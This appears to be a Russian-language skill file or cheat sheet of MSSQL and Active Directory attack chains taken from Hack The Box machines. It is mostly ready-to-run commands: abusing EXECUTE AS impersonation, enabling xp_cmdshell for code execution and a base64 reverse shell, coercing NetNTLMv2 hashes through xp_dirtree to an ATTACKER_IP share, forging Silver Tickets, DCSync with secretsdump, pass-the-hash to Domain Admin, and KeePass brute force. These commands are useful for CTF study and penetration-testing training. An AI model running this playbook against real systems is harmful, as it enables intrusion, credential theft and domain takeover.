---
name: "mssql-ad-attack-chain"
description: "Цепочки атак через MSSQL в домене Active Directory и сопутствующие AD-техники. MSSQL login impersonation (EXECUTE AS), извлечение кредов из прикладной БД + PBKDF2 брут,"
---
# MSSQL + AD — цепочки атак (HTB Eighteen, Signed, Overwatch, Puppy)

## 1. MSSQL login impersonation (Eighteen)
Пользователь с правом IMPERSONATE на других логинов:
```sql
-- перечислить impersonation
SELECT * FROM sys.server_permissions WHERE permission_name = 'IMPERSONATE';
-- найти цепочку (напр. login -> sa)
EXECUTE AS LOGIN = 'sa'; SELECT SYSTEM_USER;
```
Инструменты: impacket `mssqlclient.py`, `netexec mssql`, `PowerUpSQL`.
```bash
nxc mssql TARGET -u kevin -p 'pass'
impacket-mssqlclient kevin:'pass'@TARGET -windows-auth
```

## 2. Извлечение кредов из прикладной БД + PBKDF2 (Eighteen)
- `SELECT name FROM sys.databases` → прикладная БД → `SELECT * FROM users` (хэши PBKDF2).
- Формат PBKDF2-HMAC-SHA256/512 → hashcat mode **10900** (или 10000 для SHA1). После крака — WinRM.

## 3. MSSQL Linked Servers → lateral (Overwatch)
```sql
SELECT * FROM sys.servers;                     -- linked servers
EXEC ('SELECT @@servername') AT [LINKED];
-- RCE на linked-сервере через xp_cmdshell:
EXEC ('sp_configure ''xp_cmdshell'',1; RECONFIGURE; EXEC xp_cmdshell ''whoami''') AT [LINKED];
```
Через linked-сервер можно получить сессию на втором хосте (часто с более высокими правами).

## 4. NetNTLMv2 через MSSQL (Responder) (Signed)
MSSQL заставляет сервер аутентифицироваться по UNC-пути → перехват хэша:
```sql
EXEC xp_dirtree '\\ATTACKER_IP\share';
-- или EXEC master..xp_fileexist '\\ATTACKER_IP\share'
```
`sudo responder -I tun0` ловит NetNTLMv2 сервис-аккаунта MSSQL → crack (hashcat 5600) → пароль сервис-аккаунта.

## 5. Kerberos Silver Ticket → sysadmin (Signed)
Имея NTLM-хэш (из крака) сервис-аккаунта MSSQL и SID домена:
```bash
# impacket ticketer / mimikatz:
impacket-ticketer -nthash HASH -domain-sid S-1-5-21-... -domain SIGNED.HTB -spn MSSQLSvc/dc01.signed.htb Administrator
export KRB5CCNAME=Administrator.ccache
impacket-mssqlclient -k -no-pass dc01.signed.htb
# -> sysadmin -> xp_cmdshell
```
SID домена получить через: `SELECT SUSER_SID()`, LDAP-запрос, или `nxc ldap`.

## 6. xp_cmdshell → RCE
```sql
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'powershell -e <base64 reverse shell>';
```

## 7. ADIDNS spoofing (Overwatch)
Подмена DNS-записей AD (ADIDNS) для перехвата аутентификации других хостов.
- https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications/adidns-spoofing
- Имея права на DNS-зоны: добавить запись на свой IP → ждать NTLM/креды.

## 8. BadSuccessor + Kerberos impersonation (Eighteen)
BadSuccessor — атака на делегирование/наследование прав в AD. С SharpHound найти путь, злоупотребить Kerberos impersonation для эскалации. Затем DCSync/дамп NTDS:
```bash
impacket-secretsdump DOMAIN/admin:'pass'@DC01 -just-dc
# Pass-the-Hash до Domain Admin
nxc smb DC01 -u Administrator -H NT_HASH -x 'whoami'
```

## 9. keepass4brute (.kdbx из NFS/SMB) (Puppy)
Нашёл `recovery.kdbx` (или .kdbx) в шаре → `keepass4brute` (https://github.com/r3nt0n/keepass4brute):
```bash
./keepass4brute.sh recovery.kdbx rockyou.txt
```
Из KeePass — доменные креды → дальше по AD.

## 10. WCF-сервис → SYSTEM (Overwatch)
Внутренний WCF-сервис с уязвимостью → выполнение от SYSTEM. Искать WCF-эндпоинты (порт .NET Message Framing 9389, или внутренние), использовать WCF-клиент/эксплойт.

## Общий флоу MSSQL-бокса
1. `nmap -p 1433` + `nxc mssql TARGET -u U -p P` (проверить доступ).
2. `impacket-mssqlclient` → перечислить impersonation, linked servers, databases.
3. Дамп кредов/хэшей из БД → crack (hashcat 1000/10900/5600).
4. NetNTLMv2 через xp_dirtree → crack сервис-аккаунта.
5. Silver Ticket / xp_cmdshell / linked server → RCE/lateral.
6. BloodHound (SharpHound) → ACL/OU путь → DCSync/PTH → DA.
